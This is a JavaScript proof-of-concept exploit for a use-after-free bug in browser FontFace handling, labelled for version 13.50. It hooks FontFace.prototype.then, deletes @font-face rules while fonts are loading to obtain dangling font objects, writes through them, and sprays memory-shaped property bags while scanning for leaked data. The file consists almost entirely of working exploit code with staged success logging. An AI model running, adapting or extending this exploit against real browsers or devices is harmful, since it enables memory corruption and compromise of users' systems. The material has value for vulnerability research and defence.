/**
 * Single consolidated 13.50 FontFace UAF POC.
 * Runs: CACHE UAF → load-window dangling → stage3 write → post-load overlap scan.
 */

import {
  MARK,
  findFaceB,
  snap,
  safeWrite,
  runWriteGate,
  sprayPropbag,
  scanGetterLeaks,
  scanLoadReturn,
  cacheUafOk,
} from "./core.js";

function applyLoadWindowTactic(tactic, sheet) {
  if (tactic === "reinsert-hostile") {
    while (sheet.cssRules.length > 0) sheet.deleteRule(0);
    document.body.offsetTop;
    sheet.insertRule("@font-face{font-family:b;src:local(Helvetica);unicode-range:U+0-10FFFF}", 0);
    document.body.offsetTop;
    while (sheet.cssRules.length > 0) sheet.deleteRule(0);
  } else {
    while (sheet.cssRules.length > 0) sheet.deleteRule(0);
  }
  document.body.offsetTop;
  if (tactic === "nested-delete-mid") {
    document.fonts.load("1em a", "A").then(() => {
      while (sheet.cssRules.length > 0) sheet.deleteRule(0);
      document.body.offsetTop;
    });
  }
}

/** Primary path — load-window thenable, dangling in outer AB return */
export function runLoadWindowChain(tactic = "nested-delete-mid") {
  return new Promise((resolve) => {
    const log = [];
    const signals = [];
    let dangling = null;

    const A = new FontFace("a", "local(Helvetica)", { unicodeRange: "U+0041" });
    document.fonts.add(A);
    void A.loaded;

    const style = document.createElement("style");
    document.head.appendChild(style);
    style.sheet.insertRule(
      '@font-face{font-family:b;src:local(Helvetica);unicode-range:U+0042;font-feature-settings:"liga" 1}',
      0,
    );
    document.body.offsetTop;

    let triggerFired = false;
    const oldThen = FontFace.prototype.then;

    const cleanup = () => {
      Object.defineProperty(FontFace.prototype, "then", { configurable: true, value: oldThen });
      try {
        style.remove();
        document.fonts.delete(A);
      } catch (_) {
        /* ignore */
      }
    };

    Object.defineProperty(FontFace.prototype, "then", {
      configurable: true,
      get() {
        if (this !== A) return undefined;
        triggerFired = true;
        dangling = findFaceB();
        if (!dangling) {
          log.push({ level: "fail", msg: "no capturedB in trigger" });
          return undefined;
        }
        applyLoadWindowTactic(tactic, style.sheet);
        safeWrite(dangling, "featureSettings", '"gate" 1');
        return undefined;
      },
    });

    document.fonts.load("1em a, b", "AB").then(async (outerF) => {
      cleanup();

      if (!triggerFired || !dangling) {
        resolve({ ok: false, log, signals, stage: "trigger-fail" });
        return;
      }

      log.push({ level: "pass", msg: "trigger fired" });
      log.push({ level: "pass", msg: `outer load len=${outerF?.length ?? 0}` });

      signals.push(...scanLoadReturn(outerF, dangling, "outer"));
      for (const s of signals) {
        log.push({ level: "signal", msg: `${s.kind} @${s.label}` });
      }

      const cacheOk = cacheUafOk(dangling);
      log.push({ level: cacheOk ? "pass" : "fail", msg: `CACHE UAF cacheOk=${cacheOk}` });

      const stage3 = runWriteGate(dangling);
      log.push({
        level: stage3.ok ? "pass" : "warn",
        msg: `stage3 write ${stage3.pass}/${stage3.total} reflecting`,
      });

      // Post-load overlap hunt (spray after outer settles — not in trigger only)
      sprayPropbag(0xc8, 0x92, 48);
      log.push({ level: "info", msg: "post-load propbag spray 48×0xc8" });

      let leaks = scanGetterLeaks(dangling, MARK);
      if (leaks.length) {
        for (const h of leaks) {
          log.push({ level: "hit", msg: `LEAK ${h.kind} ${h.prop}: ${h.sample}` });
          signals.push({ kind: "getter-leak", ...h });
        }
      } else {
        log.push({ level: "info", msg: "no RC13 getter leak (read8 still blocked)" });
      }

      try {
        await document.fonts.load("1em a", "A");
        sprayPropbag(0xc8, 0x92, 16);
        leaks = scanGetterLeaks(dangling, MARK);
        for (const h of leaks) {
          log.push({ level: "hit", msg: `LEAK post-pump ${h.prop}: ${h.sample}` });
        }
      } catch (_) {
        /* ignore */
      }

      try {
        await dangling.load("B");
        if (!document.fonts.has(dangling)) {
          log.push({ level: "signal", msg: "self-load-still-dangling" });
          signals.push({ kind: "self-load-dangling" });
        }
      } catch (_) {
        /* ignore */
      }

      resolve({
        ok: true,
        tactic,
        cacheOk,
        stage3,
        signals,
        leaks,
        readOk: leaks.length > 0,
        snap: snap(dangling),
        log,
      });
    }).catch((e) => {
      cleanup();
      resolve({ ok: false, log, error: e.message, stage: "outer-reject" });
    });

    setTimeout(cleanup, 20000);
  });
}

/** Alternate entry — pending-delete mid-load, no thenable hook */
export async function runPendingDeleteChain(fam = "dlchain") {
  const log = [];
  const signals = [];

  const st = document.createElement("style");
  st.textContent = `@font-face{font-family:${fam};src:local(Helvetica);unicode-range:U+0041,U+0042}`;
  document.head.appendChild(st);
  document.body.offsetTop;

  const jsFace = new FontFace(fam, "local(Helvetica)", { unicodeRange: "U+0042" });
  document.fonts.add(jsFace);
  void jsFace.loaded;

  const p = document.fonts.load(`1em ${fam}`, "AB");
  while (st.sheet.cssRules.length) st.sheet.deleteRule(0);
  document.body.offsetTop;

  const ret = await p;
  let dangling = null;
  if (ret?.length) {
    for (const f of ret) {
      if (!document.fonts.has(f)) dangling = f;
    }
  }

  try {
    st.remove();
    document.fonts.delete(jsFace);
  } catch (_) {
    /* ignore */
  }

  if (!dangling) {
    log.push({ level: "fail", msg: "no dangling ref in load() return" });
    return { ok: false, log, signals, stage: "no-dangling" };
  }

  log.push({ level: "signal", msg: `dangling-entry status=${dangling.status}` });
  signals.push({ kind: "dangling-entry" });

  safeWrite(dangling, "featureSettings", '"gate" 1');
  const stage3 = runWriteGate(dangling);
  log.push({ level: stage3.ok ? "pass" : "warn", msg: `stage3 ${stage3.pass}/${stage3.total}` });

  sprayPropbag();
  const leaks = scanGetterLeaks(dangling, MARK);
  if (leaks.length) {
    for (const h of leaks) log.push({ level: "hit", msg: `LEAK ${h.prop}` });
  } else {
    log.push({ level: "info", msg: "no getter leak" });
  }

  return { ok: true, stage3, signals, leaks, readOk: leaks.length > 0, snap: snap(dangling), log };
}

/** Full POC — both entries + summary */
export async function runFullPoc() {
  const sections = [];

  sections.push({ name: "A — load-window (nested-delete-mid)", result: await runLoadWindowChain("nested-delete-mid") });
  sections.push({ name: "B — pending-delete chain", result: await runPendingDeleteChain() });

  const summary = {
    entryA: sections[0].result.ok && sections[0].result.signals?.some((s) => s.kind === "dangling-in-return"),
    entryB: sections[1].result.ok,
    stage3A: sections[0].result.stage3?.ok,
    stage3B: sections[1].result.stage3?.ok,
    readOk: sections.some((s) => s.result.readOk),
  };

  return { sections, summary };
}
